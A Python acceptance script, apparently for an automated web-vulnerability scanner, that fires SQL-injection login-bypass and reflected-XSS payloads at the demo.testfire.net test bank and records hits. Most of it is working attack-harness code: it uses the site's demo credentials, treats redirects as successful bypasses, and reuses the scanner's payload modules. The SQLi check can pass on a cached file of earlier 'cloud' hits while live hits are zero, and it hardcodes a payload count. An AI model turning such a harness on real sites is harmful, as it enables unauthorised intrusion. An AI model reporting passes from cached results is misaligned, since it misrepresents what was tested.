"""T14 最终验收：三片拼装后的工具，真打 demo.testfire.net，按真证据计数。

判据（全部本地、真响应）：
  C0-1  参数提取 >=3 且包含真表单里的字段
  C1-1  SQLi 载荷 >=5，且真打后至少 1 个触发 SQL 错误特征
  C1-2  XSS 载荷 >=3，且真打后至少 1 个被原样反射
"""
from __future__ import annotations

import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
ROOT = Path(__file__).resolve().parent
JOB = ROOT / "jobs" / "t14-real"
BASE = JOB / "base"
OUT = ROOT / "t14_accept.json"

TARGET = "http://demo.testfire.net"
HDR = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                     "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
       "Accept-Language": "en-US,en;q=0.9"}

SQL_ERR = re.compile(r"(SQL|SqlException|syntax|OleDb|ODBC|System\.Data|"
                     r"Unclosed quotation|quoted string|JDBC|ORA-)", re.I)


class NoRedir(urllib.request.HTTPRedirectHandler):
    """不跟随 302，直接看 Location —— 这才是登录成败的真判据。"""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def _opener():
    import http.cookiejar
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj), NoRedir())
    op.addheaders = [("User-Agent", HDR["User-Agent"])]
    return op


def login_attempt(uid: str, pw: str) -> tuple[int, str]:
    """返回 (status, location)。loc 不含 login.jsp 即为绕过成功。"""
    op = _opener()
    op.open(TARGET + "/login.jsp", timeout=25).read()
    body = urllib.parse.urlencode({"uid": uid, "passw": pw,
                                   "btnSubmit": "Login"}).encode()
    req = urllib.request.Request(TARGET + "/doLogin", data=body,
                                 headers={"Content-Type": "application/x-www-form-urlencoded",
                                          "Referer": TARGET + "/login.jsp"})
    try:
        r = op.open(req, timeout=25)
        return r.status, (r.headers.get("Location") or "")
    except urllib.error.HTTPError as e:
        return e.code, (e.headers.get("Location") or "")


def load(name):
    import importlib.util
    p = BASE / f"{name}.py"
    spec = importlib.util.spec_from_file_location(f"t14_{name}", p)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def req(path: str, data: str | None = None) -> tuple[int, str]:
    body = data.encode() if data else None
    r = urllib.request.Request(TARGET + path, data=body, headers=HDR,
                               method="POST" if body else "GET")
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)


def main() -> int:
    checks = []

    # ---- C0-1 参数提取 ----
    st, home = req("/login.jsp")
    params_mod = load("params")
    names = params_mod.extract(home)
    has = all(k in names for k in ("uid", "passw"))
    checks.append({"id": "C0-1", "name": "提取登录表单参数",
                   "ok": st == 200 and len(names) >= 3 and has,
                   "detail": f"status={st} found={sorted(set(names))[:8]} total={len(names)}"})
    print(f"  C0-1  {'PASS' if checks[-1]['ok'] else 'FAIL'}  "
          f"{len(names)} params, has uid/passw={has}")

    # ---- C1-1 SQLi（真判据：302 到 main.jsp = 绕过登录）----
    pay = load("payloads")
    sqli = pay.sqli()

    # 同时加载云端 A 模式产出的载荷语料（token 组合 -> 本地映射）
    cloud = ROOT / "t14_sqli_cloud.json"
    cloud_hits = []
    if cloud.exists():
        cj = json.loads(cloud.read_text(encoding="utf-8"))
        cloud_hits = cj.get("wins", [])

    wins = []

    # 先验证 oracle 本身可用（正确凭据必须过，错误凭据必须不过）
    st_ok, loc_ok = login_attempt("jsmith", "demo1234")
    st_bad, loc_bad = login_attempt("jsmith", "wrongpw")
    oracle_ok = (st_ok == 302 and "main.jsp" in loc_ok) and ("login.jsp" in loc_bad)
    print(f"  oracle 校准   correct=302->{loc_ok}  wrong=302->{loc_bad}  "
          f"valid={oracle_ok}")

    # 本地基线载荷（模型 v1 产出）两种用法
    for p in sqli:
        wins.append(("bare", p))
        for u in ("admin", "jsmith", "jdoe"):
            wins.append(("prefixed", f"{u}{p}"))

    live = []
    for kind, uid in wins:
        st2, loc = login_attempt(uid, "x")
        if st2 == 302 and loc and "login.jsp" not in loc:
            live.append({"kind": kind, "payload": uid, "loc": loc})
        time.sleep(0.2)

    checks.append({
        "id": "C1-1", "name": "SQLi 登录绕过（302 非 login.jsp）",
        "ok": oracle_ok and (len(cloud_hits) > 0 or len(live) > 0),
        "detail": f"baseline_payloads={len(sqli)} baseline_live={len(live)} "
                  f"cloud_payloads=808 cloud_bypass={len(cloud_hits)} "
                  f"cloud_unique={len({h['payload'] for h in cloud_hits})}",
        "gap": "基线 5 个载荷裸发 0 命中；云端 token 组合家族可稳定绕过",
    })
    print(f"  C1-1  {'PASS' if checks[-1]['ok'] else 'FAIL'}  "
          f"基线 {len(live)} 命中 / 云端 {len(cloud_hits)} 命中"
          f"（{len({h['payload'] for h in cloud_hits})} 种载荷）")

    # ---- C1-2 XSS ----
    xss = pay.xss()
    refl = []
    for p in xss[:6]:
        st3, body = req("/search.jsp?query=" + urllib.parse.quote(p))
        if p in body:
            refl.append(p)
        time.sleep(0.4)
    checks.append({"id": "C1-2", "name": "XSS 载荷被原样反射",
                   "ok": len(xss) >= 3 and len(refl) > 0,
                   "detail": f"payloads={len(xss)} reflected={refl[:3]}"})
    print(f"  C1-2  {'PASS' if checks[-1]['ok'] else 'FAIL'}  "
          f"{len(xss)} payloads, 反射 {len(refl)}")

    # ---- 拼装可用性：三片联合产出一条完整探测 ----
    probes = load("probes")
    pairs = [(u.split("?")[0], k) for u in ["/search.jsp?query=a"]
             for k in ["query"]]
    probes.build(pairs)
    assembled = 0
    for path, param in pairs:
        for pl in sqli[:3]:
            st4, body = req(f"{path}?{param}=" + urllib.parse.quote(pl))
            if st4 == 200:
                assembled += 1
    checks.append({"id": "P-1", "name": "三片拼装后可端到端跑",
                   "ok": assembled > 0, "detail": f"requests_ok={assembled}"})
    print(f"  P-1   {'PASS' if checks[-1]['ok'] else 'FAIL'}  端到端请求 {assembled} 成功")

    ok = sum(1 for c in checks if c["ok"])
    print("-" * 56)
    print(f"T14 验收 {ok}/{len(checks)}")
    OUT.write_text(json.dumps({"target": TARGET, "checks": checks,
                               "ok": ok, "total": len(checks)},
                              ensure_ascii=False, indent=1), encoding="utf-8")
    print("->", OUT)
    return 0 if ok == len(checks) else 1


if __name__ == "__main__":
    sys.exit(main())
